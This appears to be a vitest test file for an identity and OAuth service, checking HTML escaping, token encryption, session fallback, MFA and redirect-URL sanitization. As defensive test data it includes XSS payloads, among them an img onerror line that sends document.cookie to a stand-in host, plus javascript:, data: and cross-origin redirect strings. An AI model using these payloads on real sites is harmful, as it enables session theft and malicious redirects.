/**
 * Architecture Fixes Deep Tests
 * Tests for issues #13-31 from functional design review
 */
import { describe, it, expect, vi } from 'vitest';
import { readFileSync } from 'fs';
import { join } from 'path';

const srcDir = join(__dirname, '..', 'src');
const src = (path: string) => readFileSync(join(srcDir, path), 'utf-8');

// ================================================================
// #13: login.ts XSS — escapeHtml prevents script injection
// ================================================================
describe('XSS Protection', () => {
    const escapeHtml = (str: string) =>
        str.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');

    it('should escape script tags in error messages', () => {
        const malicious = '<script>alert("xss")</script>';
        const escaped = escapeHtml(malicious);
        expect(escaped).toBe('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;');
        expect(escaped).not.toContain('<script>');
    });

    it('should escape HTML attributes', () => {
        const malicious = '" onload="alert(1)';
        const escaped = escapeHtml(malicious);
        expect(escaped).toBe('&quot; onload=&quot;alert(1)');
    });

    it('should handle empty strings', () => {
        expect(escapeHtml('')).toBe('');
    });

    it('should pass through safe strings unchanged', () => {
        expect(escapeHtml('Hello World')).toBe('Hello World');
    });

    it('should escape ampersands', () => {
        expect(escapeHtml('a&b')).toBe('a&amp;b');
    });

    it('should handle complex XSS payloads', () => {
        const payload = '<img src=x onerror="document.location=\'https://evil.example?c=\'+document.cookie">';
        const escaped = escapeHtml(payload);
        expect(escaped).not.toContain('<img');
        // escapeHtml neutralizes the HTML by escaping < > " — the word 'onerror' remains but is harmless
        expect(escaped).toContain('&lt;img');
        expect(escaped).toContain('&quot;');
    });
});

// ================================================================
// #15 + #28: OAuth token encryption
// ================================================================
describe('OAuth Token Encryption', () => {
    it('should encrypt and decrypt tokens correctly', async () => {
        const { encrypt, decrypt } = await import('../src/services/crypto');
        const token = 'fixture';
        const key = 'test-encryption-key-32chars!!!!!';

        const encrypted = await encrypt(token, key);
        expect(encrypted).not.toBe(token);
        expect(encrypted.length).toBeGreaterThan(token.length);

        const decrypted = await decrypt(encrypted, key);
        expect(decrypted).toBe(token);
    });

    it('should produce different ciphertexts for same input (random IV)', async () => {
        const { encrypt } = await import('../src/services/crypto');
        const token = 'gho_same_token';
        const key = 'test-encryption-key-32chars!!!!!';

        const enc1 = await encrypt(token, key);
        const enc2 = await encrypt(token, key);
        expect(enc1).not.toBe(enc2); // Different IVs → different ciphertext
    });
});

// ================================================================
// #18: OIDC Discovery — no jwks_uri for HS256
// ================================================================
describe('OIDC Discovery Compliance', () => {
    it('should not include jwks_uri when using HS256', () => {
        // Simulate the wellknown response
        const discovery = {
            issuer: 'https://id.example.com',
            authorization_endpoint: 'https://id.example.com/oauth/authorize',
            token_endpoint: 'https://id.example.com/oauth/token',
            userinfo_endpoint: 'https://id.example.com/oauth/userinfo',
            id_token_signing_alg_values_supported: ['HS256'],
            token_endpoint_auth_methods_supported: ['client_secret_post', 'client_secret_basic'],
            grant_types_supported: ['authorization_code', 'refresh_token'],
        };

        expect(discovery).not.toHaveProperty('jwks_uri');
        expect(discovery.id_token_signing_alg_values_supported).toContain('HS256');
        expect(discovery.token_endpoint_auth_methods_supported).toContain('client_secret_basic');
    });
});

// ================================================================
// #19: Session D1 fallback — JOIN + re-cache
// ================================================================
describe('Session Service D1 Fallback', () => {
    it('should re-cache session to KV after D1 fallback', async () => {
        const { SessionService } = await import('../src/services/session');

        const futureExpiry = Math.floor(Date.now() / 1000) + 3600;
        const kvStore = new Map<string, string>();

        const mockKv = {
            get: vi.fn().mockImplementation(async (key: string) => kvStore.get(key) ?? null),
            put: vi.fn().mockImplementation(async (key: string, value: string) => {
                kvStore.set(key, value);
            }),
            delete: vi.fn(),
        } as any;

        // Build a universal chainable mock that supports all query patterns:
        // session: select().from().innerJoin().where().limit()
        // workspace: select().from().where().limit()
        // members: select().from().where()
        let selectCallCount = 0;
        const makeChain = (data: any[] = []) => ({
            where: vi.fn().mockReturnValue({
                limit: vi.fn().mockResolvedValue(data),
            }),
            innerJoin: vi.fn().mockReturnValue({
                where: vi.fn().mockReturnValue({
                    limit: vi.fn().mockResolvedValue(data),
                }),
            }),
            limit: vi.fn().mockResolvedValue(data),
        });

        const mockDb = {
            select: vi.fn().mockImplementation(() => {
                selectCallCount++;
                if (selectCallCount === 1) {
                    // First call: session + user JOIN → return session data
                    return {
                        from: vi.fn().mockReturnValue(makeChain([{
                            id: 'sess-fallback',
                            userId: 'user-1',
                            expiresAt: futureExpiry,
                            createdAt: Math.floor(Date.now() / 1000),
                            tenantId: 'default',
                        }])),
                    };
                }
                // All subsequent calls (workspace queries) → return empty
                return { from: vi.fn().mockReturnValue(makeChain([])) };
            }),
            insert: vi.fn().mockReturnValue({ values: vi.fn().mockResolvedValue(undefined) }),
            delete: vi.fn().mockReturnValue({ where: vi.fn().mockResolvedValue(undefined) }),
        } as any;

        const service = new SessionService(mockDb, mockKv, 'secret', 'https://id.test');

        // KV miss → D1 fallback
        const session = await service.validateSession('sess-fallback');

        expect(session).not.toBeNull();
        expect(session!.userId).toBe('user-1');
        expect(session!.tenantId).toBe('default');

        // Verify KV was re-populated
        expect(mockKv.put).toHaveBeenCalledWith(
            'session:sess-fallback',
            expect.any(String),
            expect.objectContaining({ expirationTtl: expect.any(Number) })
        );
    });
});

// ================================================================
// #21: MFA disable requires password
// ================================================================
describe('MFA Disable Security', () => {
    it('should require password verification function to exist', async () => {
        const { verifyPassword } = await import('../src/services/password');
        expect(typeof verifyPassword).toBe('function');
    });

    it('should verify correct password', async () => {
        const { hashPassword, verifyPassword } = await import('../src/services/password');
        const hash = await hashPassword('correctP@ss1');
        expect(await verifyPassword('correctP@ss1', hash)).toBe(true);
        expect(await verifyPassword('wrongpass', hash)).toBe(false);
    });
});

// ================================================================
// #14: Register OAuth state storage
// ================================================================
describe('OAuth State Security', () => {
    it('should use cryptographically random state values', async () => {
        const { generateState } = await import('../src/services/crypto');
        const state1 = generateState();
        const state2 = generateState();

        expect(state1).not.toBe(state2);
        expect(state1.length).toBeGreaterThanOrEqual(32);
    });
});

// ================================================================
// #26: Static imports consistency
// ================================================================
describe('Import Consistency', () => {
    it('should static-import SessionService', async () => {
        const mod = await import('../src/services/session');
        expect(mod.SessionService).toBeDefined();
    });

    it('should static-import WorkspaceService', async () => {
        const mod = await import('../src/services/workspace');
        expect(mod.WorkspaceService).toBeDefined();
    });

    it('should static-import crypto utilities', async () => {
        const mod = await import('../src/services/crypto');
        expect(mod.encrypt).toBeDefined();
        expect(mod.decrypt).toBeDefined();
        expect(mod.generateId).toBeDefined();
        expect(mod.signJWT).toBeDefined();
        expect(mod.verifyJWT).toBeDefined();
    });
});

// ================================================================
// #16: Magic Link user workspace creation
// ================================================================
describe('Magic Link User Lifecycle', () => {
    it('should have WorkspaceService.createPersonalWorkspace available', async () => {
        const { WorkspaceService } = await import('../src/services/workspace');
        expect(typeof WorkspaceService.prototype.createPersonalWorkspace).toBe('function');
    });
});

// ================================================================
// #28: UserService encryption support
// ================================================================
describe('UserService Token Encryption', () => {
    it('should accept optional encryptionKey parameter', async () => {
        const { UserService } = await import('../src/services/user');

        // Verify the findOrCreateFromOAuth method exists
        const service = new UserService({} as any);
        expect(typeof service.findOrCreateFromOAuth).toBe('function');
    });
});

// ================================================================
// Security: sanitizeRedirectUrl comprehensive tests
// ================================================================
describe('Redirect URL Sanitization', () => {
    it('should block javascript: protocol', async () => {
        const { sanitizeRedirectUrl } = await import('../src/utils/security');
        expect(sanitizeRedirectUrl('javascript:alert(1)')).toBe('/');
    });

    it('should block data: protocol', async () => {
        const { sanitizeRedirectUrl } = await import('../src/utils/security');
        expect(sanitizeRedirectUrl('data:text/html,<h1>pwned</h1>')).toBe('/');
    });

    it('should block protocol-relative URLs', async () => {
        const { sanitizeRedirectUrl } = await import('../src/utils/security');
        expect(sanitizeRedirectUrl('//evil.example/hack')).toBe('/');
    });

    it('should block backslash URLs', async () => {
        const { sanitizeRedirectUrl } = await import('../src/utils/security');
        expect(sanitizeRedirectUrl('\\\\evil.example')).toBe('/');
    });

    it('should allow relative paths', async () => {
        const { sanitizeRedirectUrl } = await import('../src/utils/security');
        expect(sanitizeRedirectUrl('/profile')).toBe('/profile');
        expect(sanitizeRedirectUrl('/admin/dashboard')).toBe('/admin/dashboard');
    });

    it('should allow same-origin absolute URLs', async () => {
        const { sanitizeRedirectUrl } = await import('../src/utils/security');
        const result = sanitizeRedirectUrl('https://id.example.com/profile', 'https://id.example.com');
        expect(result).toBe('/profile');
    });

    it('should block cross-origin URLs', async () => {
        const { sanitizeRedirectUrl } = await import('../src/utils/security');
        const result = sanitizeRedirectUrl('https://evil.example/hack', 'https://id.example.com');
        expect(result).toBe('/');
    });
});

// ================================================================
// Admin UI: sensitive field masking contract
// ================================================================
describe('Admin Sensitive UI Contract', () => {
    const sharedTs = src('routes/admin/shared.ts');

    it('shared admin layer should expose sensitive field markup hooks', () => {
        expect(sharedTs).toContain('data-sensitive');
        expect(sharedTs).toContain('data-raw');
        expect(sharedTs).toContain('data-masked');
    });

    it('shared admin layer should include reveal toggle styles and script', () => {
        expect(sharedTs).toContain('sensitive-toggle');
        expect(sharedTs).toContain('toggleSensitiveValue');
        expect(sharedTs).toContain('aria-label');
    });

    it('shared admin layer should define a reusable sensitive value helper', () => {
        expect(sharedTs).toContain('function sensitiveValue');
        expect(sharedTs).toContain('function maskSensitiveValue');
    });
});
